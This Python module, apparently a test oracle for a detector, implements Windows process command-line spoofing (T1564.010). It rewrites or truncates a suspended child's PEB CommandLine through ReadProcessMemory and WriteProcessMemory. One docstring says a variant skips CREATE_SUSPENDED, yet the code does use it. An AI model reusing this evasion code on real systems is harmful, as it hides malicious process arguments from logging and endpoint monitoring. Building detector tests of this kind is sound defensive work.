"""Lab payload: rewrite the command line of a child created suspended (MITRE T1564.010), ctypes only.

This is the *oracle* the detector is tested against, not a detector component: it is deliberately independent of
`argspoof/` so a shared bug cannot hide. Only the caller's own child is touched; nothing else is opened.

The technique: CreateProcess(CREATE_SUSPENDED) freezes the child before its first thread runs, so
RTL_USER_PROCESS_PARAMETERS.CommandLine can be edited in place and the child then parses the edited string.
`truncate_bytes` shortens CommandLine.Length without touching the buffer, which is the "length tamper" variant.
"""
from __future__ import annotations

import ctypes
import time
from ctypes import wintypes as w

CREATE_SUSPENDED = 0x4
PROCESS_ACCESS = 0x1000 | 0x0010 | 0x0020 | 0x0008  # QUERY_LIMITED_INFORMATION | VM_READ | VM_WRITE | VM_OPERATION
PEB_PROCESS_PARAMETERS_OFFSET = 0x20
PARAMS_CMDLINE_OFFSET = 0x70

_k32 = ctypes.WinDLL("kernel32", use_last_error=True)
_ntdll = ctypes.WinDLL("ntdll")

_k32.CreateProcessW.argtypes = [w.LPCWSTR, w.LPWSTR, ctypes.c_void_p, ctypes.c_void_p, w.BOOL, w.DWORD,
                                ctypes.c_void_p, w.LPCWSTR, ctypes.c_void_p, ctypes.c_void_p]
_k32.CreateProcessW.restype = w.BOOL
_k32.OpenProcess.argtypes = [w.DWORD, w.BOOL, w.DWORD]
_k32.OpenProcess.restype = w.HANDLE
_k32.ReadProcessMemory.argtypes = [w.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p]
_k32.ReadProcessMemory.restype = w.BOOL
_k32.WriteProcessMemory.argtypes = [w.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p]
_k32.WriteProcessMemory.restype = w.BOOL
_k32.ResumeThread.argtypes = [w.HANDLE]
_k32.ResumeThread.restype = w.DWORD
_k32.CloseHandle.argtypes = [w.HANDLE]
_ntdll.NtQueryInformationProcess.argtypes = [w.HANDLE, ctypes.c_int, ctypes.c_void_p, w.ULONG,
                                             ctypes.POINTER(w.ULONG)]
_ntdll.NtQueryInformationProcess.restype = ctypes.c_long


class STARTUPINFO(ctypes.Structure):
    _fields_ = [("cb", w.DWORD), ("lpReserved", w.LPWSTR), ("lpDesktop", w.LPWSTR), ("lpTitle", w.LPWSTR),
                ("dwX", w.DWORD), ("dwY", w.DWORD), ("dwXSize", w.DWORD), ("dwYSize", w.DWORD),
                ("dwXCountChars", w.DWORD), ("dwYCountChars", w.DWORD), ("dwFillAttribute", w.DWORD),
                ("dwFlags", w.DWORD), ("wShowWindow", w.WORD), ("cbReserved2", w.WORD),
                ("lpReserved2", ctypes.c_void_p), ("hStdInput", w.HANDLE), ("hStdOutput", w.HANDLE),
                ("hStdError", w.HANDLE)]


class PROCESS_INFORMATION(ctypes.Structure):
    _fields_ = [("hProcess", w.HANDLE), ("hThread", w.HANDLE), ("dwProcessId", w.DWORD), ("dwThreadId", w.DWORD)]


class _BasicInformation(ctypes.Structure):
    _fields_ = [("ExitStatus", ctypes.c_void_p), ("PebBaseAddress", ctypes.c_void_p)] + \
               [(n, ctypes.c_void_p) for n in ("AffinityMask", "BasePriority", "UniqueProcessId",
                                               "InheritedFromUniqueProcessId")]


class _UnicodeString(ctypes.Structure):
    _fields_ = [("Length", ctypes.c_ushort), ("MaximumLength", ctypes.c_ushort), ("Buffer", ctypes.c_void_p)]


def _read(h, addr: int, size: int) -> bytes:
    buf = ctypes.create_string_buffer(size)
    got = ctypes.c_size_t(0)
    if not _k32.ReadProcessMemory(h, ctypes.c_void_p(addr), buf, size, ctypes.byref(got)) or got.value != size:
        raise OSError(ctypes.get_last_error(), f"ReadProcessMemory(0x{addr:x}, {size})")
    return buf.raw


def _write(h, addr: int, data: bytes) -> None:
    buf = ctypes.create_string_buffer(data, len(data))
    got = ctypes.c_size_t(0)
    if not _k32.WriteProcessMemory(h, ctypes.c_void_p(addr), buf, len(data), ctypes.byref(got)) or got.value != len(data):
        raise OSError(ctypes.get_last_error(), f"WriteProcessMemory(0x{addr:x}, {len(data)})")


def spawn_suspended(command_line: str) -> PROCESS_INFORMATION:
    si = STARTUPINFO()
    si.cb = ctypes.sizeof(si)
    pi = PROCESS_INFORMATION()
    buf = ctypes.create_unicode_buffer(command_line, len(command_line) + 1)
    if not _k32.CreateProcessW(None, buf, None, None, False, CREATE_SUSPENDED, None, None,
                               ctypes.byref(si), ctypes.byref(pi)):
        raise OSError(ctypes.get_last_error(), "CreateProcessW(CREATE_SUSPENDED)")
    return pi


def spoof(pi: PROCESS_INFORMATION, fake: str | None = None, truncate_bytes: int = 0) -> None:
    """Rewrite the child's PEB command line while it is still suspended.

    `fake` replaces the text (must fit in the existing MaximumLength); `truncate_bytes` shortens Length only,
    leaving the buffer untouched. The child must not have been resumed yet.
    """
    h = _k32.OpenProcess(PROCESS_ACCESS, False, pi.dwProcessId)
    if not h:
        raise OSError(ctypes.get_last_error(), "OpenProcess")
    try:
        pbi = _BasicInformation()
        ret = w.ULONG(0)
        if _ntdll.NtQueryInformationProcess(h, 0, ctypes.byref(pbi), ctypes.sizeof(pbi), ctypes.byref(ret)) != 0:
            raise OSError("NtQueryInformationProcess(ProcessBasicInformation)")
        params = int.from_bytes(_read(h, pbi.PebBaseAddress + PEB_PROCESS_PARAMETERS_OFFSET, 8), "little")
        block = _read(h, params, 0x80)
        us = _UnicodeString.from_buffer_copy(block, PARAMS_CMDLINE_OFFSET)
        if fake is not None:
            data = fake.encode("utf-16-le")
            if len(data) > us.MaximumLength:
                raise ValueError(f"fake command line needs {len(data)} bytes, the PEB allows {us.MaximumLength}")
            _write(h, us.Buffer, data)
            length = len(data)
        else:
            length = us.Length
        length -= truncate_bytes
        if length < 0:
            raise ValueError("truncate_bytes exceeds the command line length")
        _write(h, params + PARAMS_CMDLINE_OFFSET, int(length).to_bytes(2, "little"))
    finally:
        _k32.CloseHandle(h)


def release(pi: PROCESS_INFORMATION) -> None:
    _k32.ResumeThread(pi.hThread)


def terminate(pi: PROCESS_INFORMATION) -> None:
    """Kill a child that was left suspended (closing the handles alone would leave it frozen forever)."""
    if pi.hProcess:
        _k32.TerminateProcess(pi.hProcess, 1)


def close(pi: PROCESS_INFORMATION) -> None:
    if pi.hThread:
        _k32.CloseHandle(pi.hThread)
    if pi.hProcess:
        _k32.CloseHandle(pi.hProcess)


def spoof_and_run(command_line: str, fake: str | None = None, truncate_bytes: int = 0) -> PROCESS_INFORMATION:
    """Spawn suspended, rewrite, resume. The caller owns the returned handles (`close` when done)."""
    pi = spawn_suspended(command_line)
    spoof(pi, fake, truncate_bytes)
    release(pi)
    return pi


def run_then_spoof(command_line: str, delay_ms: int = 1000, fake: str | None = None,
                   truncate_bytes: int = 0) -> PROCESS_INFORMATION:
    """Spawn normally, let it run, then rewrite its command line: the variant that never goes through
    CREATE_SUSPENDED, so the detector has no resume checkpoint to hide behind — only the timed or randomized
    re-read can see it."""
    pi = spawn_suspended(command_line)
    release(pi)
    time.sleep(delay_ms / 1000)
    spoof(pi, fake, truncate_bytes)
    return pi


if __name__ == "__main__":  # manual playground: python -m lab.peb_overwrite
    p = spawn_suspended(r"cmd.exe /c ping -n 5 127.0.0.1")
    spoof(p, fake=r"cmd.exe /c ping -n 5 192.0.2.1")
    release(p)
    print(f"spoofed pid={p.dwProcessId}; check it with the detector, then Ctrl+C")
    try:
        time.sleep(60)
    finally:
        close(p)
